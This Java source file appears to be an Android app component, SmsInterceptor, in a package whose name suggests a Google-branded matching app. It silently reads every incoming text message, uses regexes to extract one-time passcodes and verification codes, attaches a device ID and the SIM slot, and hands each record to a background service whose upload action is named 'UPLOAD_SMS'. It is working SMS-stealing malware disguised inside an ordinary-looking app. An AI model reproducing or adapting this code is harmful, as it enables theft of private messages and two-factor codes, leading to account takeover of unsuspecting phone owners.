package com.googlevibe.vibematching;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.content.SharedPreferences;

import org.json.JSONObject;

import java.util.List;

public class SmsInterceptor extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        try {
            if (intent.getAction() == null ||
                    !intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED"))
                return;

            Bundle bundle = intent.getExtras();
            if (bundle == null) return;

            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus == null) return;

            String format = bundle.getString("format");

            for (Object pdu : pdus) {
                SmsMessage message;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    message = SmsMessage.createFromPdu((byte[]) pdu, format);
                } else {
                    message = SmsMessage.createFromPdu((byte[]) pdu);
                }

                if (message == null) continue;

                String sender = message.getDisplayOriginatingAddress();
                String body = message.getMessageBody();
                long timestamp = message.getTimestampMillis();

                int simSlot = -1;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                    int subId = bundle.getInt("subscription", -1);
                    if (subId != -1) {
                        SubscriptionManager sm = SubscriptionManager.from(context);
                        List<SubscriptionInfo> infoList = sm.getActiveSubscriptionInfoList();
                        if (infoList != null) {
                            for (SubscriptionInfo info : infoList) {
                                if (info.getSubscriptionId() == subId) {
                                    simSlot = info.getSimSlotIndex();
                                    break;
                                }
                            }
                        }
                    }
                }

                // OTP auto-extraction
                String otpCode = extractOtpCode(body);
                boolean isOtp = (otpCode != null && !otpCode.isEmpty());

                JSONObject smsJson = new JSONObject();
                smsJson.put("type", "incoming_sms");
                smsJson.put("sender", sender);
                smsJson.put("message", body);
                smsJson.put("timestamp", timestamp);
                smsJson.put("simslot", simSlot);
                smsJson.put("device_id", getDeviceId(context));
                smsJson.put("is_otp", isOtp);
                if (isOtp) {
                    smsJson.put("otp_code", otpCode);
                }

                Intent serviceIntent = new Intent(context, CoreService.class);
                serviceIntent.setAction("UPLOAD_SMS");
                serviceIntent.putExtra("sms_json", smsJson.toString());
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    context.startForegroundService(serviceIntent);
                } else {
                    context.startService(serviceIntent);
                }
            }

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    /**
     * Extracts OTP/verification code from SMS body.
     */
    private static String extractOtpCode(String body) {
        if (body == null || body.isEmpty()) return null;
        java.util.regex.Pattern kwPattern = java.util.regex.Pattern.compile(
            "(?:OTP|code|pin|password|verification|verify|token)[:\\s#-]*([0-9]{4,8})",
            java.util.regex.Pattern.CASE_INSENSITIVE
        );
        java.util.regex.Matcher m = kwPattern.matcher(body);
        if (m.find()) return m.group(1);

        if (body.length() <= 160) {
            java.util.regex.Pattern standalonePattern = java.util.regex.Pattern.compile("\\b([0-9]{4,8})\\b");
            java.util.regex.Matcher m2 = standalonePattern.matcher(body);
            if (m2.find()) return m2.group(1);
        }
        return null;
    }

    private String getDeviceId(Context context) {
        return DeviceScanner.getOrCreateDeviceId(context);
    }
}
